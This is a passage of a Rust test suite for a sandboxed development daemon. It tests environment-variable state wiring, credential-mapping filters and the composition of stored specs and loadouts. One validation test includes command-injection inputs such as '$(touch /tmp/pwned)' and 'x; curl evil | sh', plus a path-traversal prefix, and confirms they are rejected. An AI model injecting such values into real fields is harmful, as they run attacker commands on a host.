        let bsr = g.by_name("go").unwrap();
        let bs = g.get(bsr).unwrap();

        let legacy = graph::SetupForPackages::build(&g, [bsr]).unwrap();

        let PackageAttrs {
            state_wiring,
            fs_mappings,
        } = extract_package_attrs(bs).unwrap();
        assert!(fs_mappings.is_empty(), "no fs mappings on this fixture");
        let composable = mfile::PackageComposable::new("go", state_wiring, fs_mappings);
        let env = |_: &str| Err(std::env::VarError::NotPresent);
        let contribution = composable.contribute(&env).unwrap();

        let composition_env_vars: std::collections::BTreeMap<String, String> = contribution
            .vars()
            .iter()
            .map(|pv| (pv.var().name().to_string(), pv.var().value().to_string()))
            .collect();
        assert_eq!(composition_env_vars, legacy.env_vars);

        // Composition's state-dir derivation (values shaped
        // `/state/<prefix>` → `prefix`) matches what
        // `SetupForPackages` extracted from `env_state_wiring`.
        let composition_state_dirs: std::collections::BTreeSet<String> = composition_env_vars
            .values()
            .filter_map(|v| v.strip_prefix("/state/"))
            .filter(|p| !p.is_empty() && !p.contains('/'))
            .map(str::to_owned)
            .collect();
        assert_eq!(composition_state_dirs, legacy.state_dirs);
    }

    /// `class = 'Credential` fs mappings are dropped by
    /// [`extract_fs_mappings`] pending the future secrets
    /// strategy. Regression guard: a package that declares one
    /// Credential entry alongside one State entry contributes only
    /// the State one to the composition path.
    #[test]
    fn credential_class_fs_mappings_are_filtered_out() {
        let layer = Layer::new_for_test(
            indoc! {
                "
                let {BuildSpec, ..} = import \"minimal.ncl\" in
                {
                    name = \"claude-code\",
                    build_deps = [],
                    cmd = \"\",
                    attrs = {
                        env_dir_mappings = [{ read_only = false, path = \"~/.claude\", class = 'State }],
                        env_file_mappings = [{ read_only = false, path = \"~/.claude.json\", class = 'Credential }],
                    },
                } | BuildSpec
                "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });
        let g = graph::Graph::new().ingest(layer).unwrap();
        let bs = g.get(g.by_name("claude-code").unwrap()).unwrap();

        let PackageAttrs { fs_mappings, .. } = extract_package_attrs(bs).unwrap();
        // `env_dir_mappings` → `Dir` (walker fans out to descendants);
        // `env_file_mappings` with `class = 'Credential` is dropped
        // entirely by the extractor.
        assert_eq!(
            fs_mappings,
            vec![mfile::PackageFsMapping::Dir {
                path: "~/.claude".to_string(),
            }],
        );
    }

    /// The other half of the credential filter: an entry this build
    /// cannot classify fails the whole extraction rather than
    /// reaching the composer as an ordinary mapping.
    ///
    /// This is the hazard the shared typed decode exists to close.
    /// While both extractors compared `class` to the string
    /// `"Credential"`, anything that didn't match — an entry with no
    /// class, or a `decode::AttrValue` that rendered enum tags some
    /// other way — was treated as "not a credential" and staged into
    /// the session. Now it is an error naming the package to go and
    /// fix.
    #[test]
    fn an_unclassifiable_fs_mapping_fails_extraction() {
        let layer = Layer::new_for_test(
            indoc! {
                "
                let {BuildSpec, ..} = import \"minimal.ncl\" in
                {
                    name = \"claude-code\",
                    build_deps = [],
                    cmd = \"\",
                    attrs = {
                        env_file_mappings = [{ read_only = false, path = \"~/.claude.json\" }],
                    },
                } | BuildSpec
                "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });
        let g = graph::Graph::new().ingest(layer).unwrap();
        let bs = g.get(g.by_name("claude-code").unwrap()).unwrap();

        let err = extract_package_attrs(bs)
            .expect_err("an entry with no class must not reach the composer");
        assert_eq!(err.kind(), std::io::ErrorKind::InvalidData);
        assert!(
            err.to_string().contains("claude-code") && err.to_string().contains("class"),
            "the error must name the package and the offending field, got {err}"
        );
    }

    /// Strict-shaped names go to `session.vars`; lenient-shaped
    /// names go to `session.vars_lenient`; unusable names are
    /// dropped (with a warn tucked into the log stream).
    ///
    /// The helper's generic bound is
    /// `IntoIterator<Item = (&String, &EnvVarValue)>`, which is
    /// satisfied by both `&IndexMap<_, _>` (the production input
    /// from `graph::Stack::build_env_vars`) and by iterators over
    /// tuples like the one this test uses. The fold logic is
    /// container-agnostic — the iteration order the container
    /// happens to provide doesn't affect correctness — so this
    /// test exercises exactly the same fold code the production
    /// path does.
    #[test]
    fn fold_stack_vars_splits_by_name_shape() {
        let mut session = mfile::Session::default();
        let vars = [
            (
                "RUST_LOG".to_string(),
                mfile::EnvVarValue::Value("info".into()),
            ),
            (
                "some-dashed-name".to_string(),
                mfile::EnvVarValue::Value("x".into()),
            ),
            (
                "a=bad=name".to_string(),
                mfile::EnvVarValue::Value("x".into()),
            ),
        ];
        fold_stack_vars_into_session(&mut session, "test-stack", vars.iter().map(|(k, v)| (k, v)));

        let strict_name = boxes::core::primitives::StrictVarName::try_new("RUST_LOG").unwrap();
        assert!(
            session.vars.contains_key(&strict_name),
            "strict-shaped went to vars"
        );
        assert_eq!(
            session.vars_lenient.len(),
            1,
            "lenient-shaped went to vars_lenient"
        );
        assert_eq!(session.vars_lenient[0].name().as_ref(), "some-dashed-name",);
    }

    /// Session-declared vars always beat stack-inherited ones.
    /// A stack fold that would clobber a session-declared var is a
    /// no-op instead — both for strict-shaped (BTreeMap `.entry`)
    /// and lenient (linear scan).
    #[test]
    fn fold_stack_vars_never_overrides_session_declared() {
        let strict_name = boxes::core::primitives::StrictVarName::try_new("RUST_LOG").unwrap();
        let mut session = mfile::Session::default();
        session.vars.insert(
            strict_name.clone(),
            boxes::core::primitives::VarValue::specified("debug"),
        );
        let lenient_entry = boxes::core::primitives::LenientVarEntry::try_new(
            "some-dashed-name",
            boxes::core::primitives::VarValue::specified("session-wins"),
        )
        .unwrap();
        session.vars_lenient.push(lenient_entry);

        let stack_vars = [
            (
                "RUST_LOG".to_string(),
                mfile::EnvVarValue::Value("info".into()),
            ),
            (
                "some-dashed-name".to_string(),
                mfile::EnvVarValue::Value("stack-loses".into()),
            ),
        ];
        fold_stack_vars_into_session(
            &mut session,
            "test-stack",
            stack_vars.iter().map(|(k, v)| (k, v)),
        );

        // Strict value untouched.
        match session.vars.get(&strict_name).unwrap() {
            boxes::core::primitives::VarValue::Specified { value } => {
                assert_eq!(value, "debug", "session-declared value survives");
            }
            other => panic!("expected Specified, got {other:?}"),
        }
        // Lenient — only the original entry, no duplicate.
        assert_eq!(session.vars_lenient.len(), 1);
        match session.vars_lenient[0].value() {
            boxes::core::primitives::VarValue::Specified { value } => {
                assert_eq!(value, "session-wins", "session-declared value survives");
            }
            other => panic!("expected Specified, got {other:?}"),
        }
    }

    /// A package declaring `env_state_wiring` with a multi-component
    /// `prefix` (e.g. `"cache/artifacts"`) never reaches the session: the
    /// legacy `SetupForPackages` path would `mkdir -p` such a prefix, but
    /// the composition path's state-dir derivation would drop it. The
    /// `attrs` contract `BuildSpec` applies refuses it when the spec
    /// loads, so the same spec with a one-name prefix is loaded first: a
    /// load error for another reason cannot pass for the refusal. The
    /// refusal's text is checked by `graph::env_setup`'s
    /// `the_prefix_rule_and_the_contract_agree`; the extraction-time
    /// check, for a spec no contract saw, by the test after this one.
    #[test]
    fn multi_component_state_wiring_prefix_errors() {
        let spec = |prefix: &str| {
            format!(
                "let {{BuildSpec, ..}} = import \"minimal.ncl\" in\n\
                 {{ name = \"bad\", build_deps = [], cmd = \"\", \
                 attrs.env_state_wiring = [{{ env_var = \"WEIRD\", prefix = \"{prefix}\" }}] }} \
                 | BuildSpec\n"
            )
        };

        let layer = Layer::new_for_test(spec("artifacts")).unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("the one-name prefix did not load, so the test proves nothing");
        });
        let g = graph::Graph::new().ingest(layer).unwrap();
        let bs = g.get(g.by_name("bad").unwrap()).unwrap();
        assert_eq!(extract_package_attrs(bs).unwrap().state_wiring.len(), 1);

        match Layer::new_for_test(spec("cache/artifacts")) {
            Ok(_) => panic!("a multi-component prefix loaded"),
            Err(decode::Error::Nickel(_)) => {}
            Err(e) => {
                e.report_to_stderr();
                panic!("the prefix was refused by the reader, not the contract");
            }
        }
    }

    /// The composition path re-checks both fields of a wiring entry for a
    /// spec that no Nickel contract has checked, such as one that arrives by
    /// wire. The spec is built by hand, so these cases reach the check
    /// whatever the contract does. Each refusal names the package, quotes
    /// the value escaped onto one line, and uses the same text as the graph.
    #[test]
    fn a_wiring_entry_the_contract_never_saw_is_refused_at_composition() {
        let spec = |env_var: &str, prefix: &str| {
            let mut entry = decode::AttrValue::Map(Default::default());
            if let decode::AttrValue::Map(m) = &mut entry {
                m.insert(
                    "env_var".to_string(),
                    decode::AttrValue::String(env_var.to_string(), None),
                );
                m.insert(
                    "prefix".to_string(),
                    decode::AttrValue::String(prefix.to_string(), None),
                );
            }
            // `BuildSpec` has a private field, so it is built from its default
            let mut b = graph::BuildSpec::default();
            b.attrs.insert("env_state_wiring".to_string(), entry);
            b.name = "bad".into();
            b
        };

        for (env_var, prefix, quoted) in [
            (
                "X[$(touch /tmp/pwned)]",
                "gocache",
                "\"X[$(touch /tmp/pwned)]\"",
            ),
            ("1A", "gocache", "\"1A\""),
            ("A\nB", "gocache", "\"A\\nB\""),
            ("GOCACHE", "..", "\"..\""),
            ("GOCACHE", "cache/artifacts", "\"cache/artifacts\""),
            ("GOCACHE", "cache:artifacts", "\"cache:artifacts\""),
            ("GOCACHE", "x; curl evil | sh", "\"x; curl evil | sh\""),
            ("GOCACHE", "a\u{1b}[2Jb", "\"a\\u{1b}[2Jb\""),
        ] {
            let b = spec(env_var, prefix);
            let err = extract_package_attrs(&b).expect_err(quoted);
            assert_eq!(err.kind(), std::io::ErrorKind::InvalidData, "{quoted}");
            let msg = err.to_string();
            assert!(msg.contains("`bad`"), "names the package: {msg}");
            assert!(msg.contains(quoted), "quotes {quoted} escaped: {msg}");
            assert!(!msg.contains(['\n', '\u{1b}']), "one line: {msg:?}");
            let graph_text = if graph::is_valid_env_var_name(env_var) {
                mfile::state_prefix_refusal("bad", prefix)
            } else {
                graph::env_var_refusal("bad", env_var)
            };
            assert_eq!(msg, graph_text, "the graph's text");
        }

        let ok = extract_package_attrs(&spec("GOCACHE", "gocache")).expect("a plain entry");
        assert_eq!(ok.state_wiring.len(), 1);
    }

    /// BOX-068: when the client sends an expanded entry, the daemon
    /// reads no `[session]` table, and each entry package joins the
    /// closure walk. An entry-only package with `env_state_wiring` then
    /// contributes its var, as a `[session]` package does.
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn entry_only_package_contributes_its_state_wiring() {
        let project = tempfile::TempDir::new().unwrap();
        std::fs::write(
            project.path().join(mfile::MFILE_NAME),
            "[session]\npackages = [\"cargo\"]\n",
        )
        .unwrap();
        let pkg_dir = project.path().join("packages").join("wired");
        std::fs::create_dir_all(&pkg_dir).unwrap();
        std::fs::write(
            pkg_dir.join("build.ncl"),
            indoc! {"
                let {build, ..} = import \"minimal.ncl\" in
                build {
                    name = \"wired\",
                    build_deps = [],
                    cmd = \"\",
                    attrs.env_state_wiring = [
                      { env_var = \"WIRED_CACHE\", prefix = \"wired\" },
                    ],
                }
            "},
        )
        .unwrap();

        let cache = tempfile::TempDir::new().unwrap();
        let state = tempfile::TempDir::new().unwrap();
        let mctx_config = mctx::ConfigBuilder::new()
            .with_cache_dir(cache.path())
            .with_state_dir(state.path())
            .with_daemon_id("test".to_string())
            .build()
            .unwrap();
        let daemon = Arc::new(mctx::DaemonContext::init(mctx_config).unwrap());
        let path = DaemonAbsPath::try_new(project.path().to_str().unwrap()).unwrap();
        let declared = paths::HostAbsPath::try_new("/home/dev/myproject").unwrap();
        let resolution = resolve_project_ctx_and_graph(&daemon, &path)
            .expect("a project with one local package resolves offline");

        let mut entry =
            boxes::wire::request::WireBoxEntry::new("check", "task", declared.clone().into());
        entry.packages = Some(vec!["wired".into()]);
        let contribution = WireContribution {
            entry: Some(Box::new(entry)),
            ..WireContribution::default()
        };
        let (project_composable, packages) =
            build_composables(&path, &declared, &resolution, &contribution, true).unwrap();

        assert!(
            project_composable.is_none(),
            "with an entry, the `[session]` table contributes nothing",
        );
        let names: Vec<&str> = packages.iter().map(|p| p.package_name()).collect();
        assert_eq!(names, ["wired"], "the entry package is walked");
        let env = |_: &str| Err(std::env::VarError::NotPresent);
        let wired = packages
            .into_iter()
            .next()
            .unwrap()
            .contribute(&env)
            .unwrap();
        let vars: Vec<(&str, &str)> = wired
            .vars()
            .iter()
            .map(|pv| (pv.var().name(), pv.var().value()))
            .collect();
        assert_eq!(vars, [("WIRED_CACHE", "/state/wired")]);

        // With no entry, the same project still reads `[session]`.
        let (project_composable, _) = build_composables(
            &path,
            &declared,
            &resolution,
            &WireContribution::default(),
            true,
        )
        .unwrap();
        assert!(project_composable.is_some());
    }

    /// The stored spec of a box started from the project's default entry
    /// with the loadout `rust`: the project's and the loadout's
    /// `env_vars`, patches, packages and hooks, as a session create
    /// stores the whole expansion (BOX-064, BOX-068, BOX-179).
    fn stored_spec_with_loadout() -> StoredSpec {
        let json = serde_json_lenient::json!({
            "v": 0,
            "entry": "default",
            "box": {"type": "session"},
            "install": {"packages": ["git", "ripgrep"]},
            "env_vars": {"PROJECT": "yes", "EDITOR": "hx"},
            "patches": [
                {"source": "conf/app.toml", "dest": ".config/app.toml"},
                {"source": "~/dotfiles/nvim", "dest": ".config/nvim"},
            ],
            "lifecycle_hooks": [
                {
                    "on_activate": {"type": "inline", "value": "echo project"},
                    "declared_by": {"kind": "project"},
                },
                {
                    "on_activate": {"type": "inline", "value": "echo rust"},
                    "declared_by": {"kind": "loadout", "name": "rust"},
                },
            ],
        });
        stored_spec(&serde_json_lenient::to_vec(&json).unwrap())
            .unwrap()
            .expect("the spec has keys the compose reads")
    }

    /// The loadout `rust`'s part of the client's contribution, as the
    /// client gates it: its variable, the file its patch resolves to, and
    /// its package. Its hooks are left to the stored spec.
    fn loadout_contribution() -> WireContribution {
        use boxes::wire::primitives::{
            WirePackageRef, WireResolvedPatch, WireResolvedVar, WireSessionPatch, WireSessionVar,
        };
        let rust = || WireSource::UserLoadout {
            name: "rust".into(),
        };
        WireContribution {
            vars: vec![WireSessionVar {
                var: WireResolvedVar {
                    name: "EDITOR".into(),
                    value: "hx".into(),
                    carries_user_data: false,
                },
                source: rust(),
            }],
            patches: vec![WireSessionPatch {
                patch: WireResolvedPatch {
                    host_path: paths::HostAbsPath::try_new("/home/dev/dotfiles/nvim/init.lua")
                        .unwrap(),
                    destination: paths::SandboxRelPath::try_new(".config/nvim/init.lua").unwrap(),
                },
                source: rust(),
            }],
            requested_packages: vec![WirePackageRef {
                name: "ripgrep".into(),
                source: rust(),
            }],
            ..WireContribution::default()
        }
    }

    /// Composes `contribution` with no daemon composables, approves every
    /// item the daemon sends for the gate, and returns the composition.
    fn compose_and_approve(contribution: WireContribution) -> boxes::core::compose::Composition {
        use boxes::wire::policy::{WireHookVerdict, WirePatchVerdict, WireVarVerdict};
        use boxes::wire::primitives::{WireResolvedVar, WireVarSpec};
        let ComposeOutcome::Pending { response, state } =
            run_composer(contribution, None, Vec::new()).unwrap()
        else {
            panic!("the project's items face the gate");
        };
        let vars = response
            .vars
            .iter()
            .map(|v| {
                let WireVarSpec::Specified { value } = &v.spec else {
                    panic!("the stored vars are literal: {v:?}");
                };
                WireVarVerdict::Approved {
                    id: v.id,
                    value: WireResolvedVar {
                        name: v.name.clone(),
                        value: value.clone(),
                        carries_user_data: false,
                    },
                }
            })
            .collect();
        let patches = response
            .patches
            .iter()
            .map(|p| WirePatchVerdict::Approved {
                id: p.id,
                host_path: paths::HostAbsPath::try_new(format!(
                    "/home/dev/myproject/{}",
                    p.source_pattern
                ))
                .unwrap(),
                destination: p.destination.clone(),
            })
            .collect();
        let lifecycle_hooks = response
            .lifecycle_hooks
            .iter()
            .map(|h| WireHookVerdict::Approved { id: h.id })
            .collect();
        boxes::daemon::composer::resume_from_verdict(
            state,
            boxes::wire::request::ContributionVerdict {
                session_id: SessionId::nil(),
                vars,
                patches,
                lifecycle_hooks,
            },
        )
        .unwrap()
    }

    /// Who declared an item: `project`, or the loadout's name.
    fn declarer(source: &boxes::core::source::Source) -> String {
        match source {
            boxes::core::source::Source::Project { .. } => "project".to_owned(),
            boxes::core::source::Source::UserLoadout { name } => name.clone(),
            other => panic!("no package declares these items: {other:?}"),
        }
    }

    /// #3257, #3467: a box created with a stored spec and no entry from
    /// the client composes the `env_vars`, patches, packages and hooks
    /// its stored spec shows. Each project item is the project's and each
    /// loadout item is its loadout's, and none composes twice.
    #[test]
    fn box_composes_vars_patches_and_loadout_hooks_from_stored_spec_alone() {
        use boxes::core::source::Provenanced;
        let declared = paths::HostAbsPath::try_new("/home/dev/myproject").unwrap();
        let mut contribution = loadout_contribution();
        compose_from_stored_spec(
            &mut contribution,
            &declared,
            &stored_spec_with_loadout(),
            true,
        );

        let entry = contribution
            .entry
            .as_deref()
            .expect("an entry from the spec");
        assert_eq!(
            (entry.name.as_str(), entry.box_type.as_str()),
            ("default", "session")
        );
        assert_eq!(entry.packages.as_deref(), Some(&["git".to_owned()][..]));

        let composed = compose_and_approve(contribution);
        let mut vars: Vec<(String, String, String)> = composed
            .vars()
            .iter()
            .map(|v| {
                (
                    v.var().name().to_owned(),
                    v.var().value().to_owned(),
                    declarer(v.source()),
                )
            })
            .collect();
        vars.sort();
        assert_eq!(
            vars,
            [
                ("EDITOR".into(), "hx".into(), "rust".into()),
                ("PROJECT".into(), "yes".into(), "project".into()),
            ]
        );
        let mut patches: Vec<(String, String)> = composed
            .patches()
            .iter()
            .map(|p| (p.patch().destination().to_string(), declarer(p.source())))
            .collect();
        patches.sort();
        assert_eq!(
            patches,
            [
                (".config/app.toml".into(), "project".into()),
                (".config/nvim/init.lua".into(), "rust".into()),
            ]
        );
        let mut packages: Vec<(String, String)> = composed
            .packages()
            .iter()
            .map(|p| (p.package().to_owned(), declarer(p.source())))
            .collect();
        packages.sort();
        assert_eq!(
            packages,
            [
                ("git".into(), "project".into()),
                ("ripgrep".into(), "rust".into()),
            ]
        );
        let hooks: Vec<(String, String)> = composed
            .lifecycle_hooks()
            .iter()
            .map(|h| {
                let script = format!("{:?}", h.hook());
                let echo = ["echo project", "echo rust"]
                    .into_iter()
                    .find(|e| script.contains(e))
                    .unwrap_or_else(|| panic!("an unknown hook: {script}"));
                (echo.to_owned(), declarer(h.source()))
            })
            .collect();
        assert_eq!(
            hooks,
            [
                ("echo project".into(), "project".into()),
                ("echo rust".into(), "rust".into()),
            ]
        );

        // With hooks off, the stored hooks compose in neither part.
        let mut unhooked = loadout_contribution();
        compose_from_stored_spec(&mut unhooked, &declared, &stored_spec_with_loadout(), false);
        assert!(unhooked.lifecycle_hooks.is_empty());
        assert!(unhooked.entry.unwrap().lifecycle_hooks.is_none());
    }

    /// #3257: when the entry the client sent disagrees with the stored
    /// spec, the stored spec's `env_vars`, patches and hooks replace the
    /// entry's, and its packages add to them. A loadout hook the
    /// contribution carries gives way to the stored one, so it composes
    /// once. A list the sent entry leaves out stays out (#3266).
    #[test]
    fn stored_spec_wins_over_disagreeing_entry() {
        use boxes::core::lifecyclehook::LifecycleHook;
        let declared = paths::HostAbsPath::try_new("/home/dev/myproject").unwrap();
        let hook = |echo: &str| -> LifecycleHook {
            serde_json_lenient::from_value(serde_json_lenient::json!({
                "on_activate": {"type": "inline", "value": echo},
            }))
            .unwrap()
        };
        let mut entry = WireBoxEntry::new("default", "session", declared.clone().into());
        entry.packages = Some(vec!["stale-pkg".into()]);
        entry.env_vars = Some(
            [(
                StrictVarName::try_new("PROJECT").unwrap(),
                VarValue::specified("stale"),
            )]
            .into(),
        );
        entry.patches = Some(Patches::empty());
        entry.lifecycle_hooks = Some(vec![hook("echo stale")]);
        let mut contribution = loadout_contribution();
        contribution.entry = Some(Box::new(entry));
        contribution.lifecycle_hooks = vec![WireProvenancedHook {
            hook: hook("echo rust").into(),
            source: WireSource::UserLoadout {
                name: "rust".into(),
            },
        }];
        compose_from_stored_spec(
            &mut contribution,
            &declared,
            &stored_spec_with_loadout(),
            true,
        );

        let entry = contribution.entry.as_deref().unwrap();
        assert_eq!(
            entry.packages.as_deref(),
            Some(&["git".to_owned(), "stale-pkg".to_owned()][..])
        );
        let vars: Vec<(&str, &VarValue)> = entry
            .env_vars
            .iter()
            .flatten()
            .map(|(name, value)| (name.as_str(), value))
            .collect();
        assert_eq!(vars, [("PROJECT", &VarValue::specified("yes"))]);
        let patches: Vec<&str> = entry.patches.iter().flatten().map(|p| p.source()).collect();
        assert_eq!(patches, ["conf/app.toml"]);
        assert_eq!(entry.lifecycle_hooks, Some(vec![hook("echo project")]));
        assert_eq!(
            contribution.lifecycle_hooks.len(),
            1,
            "{:?}",
            contribution.lifecycle_hooks
        );

        // An entry that sends no `env_vars` or `patches`, as a task entry
        // does, gets none from the stored spec.
        let mut task = loadout_contribution();
        task.entry = Some(Box::new(WireBoxEntry::new(
            "check",
            "task",
            declared.clone().into(),
        )));
        compose_from_stored_spec(&mut task, &declared, &stored_spec_with_loadout(), true);
        let entry = task.entry.unwrap();
        assert!(entry.env_vars.is_none() && entry.patches.is_none());
    }
}
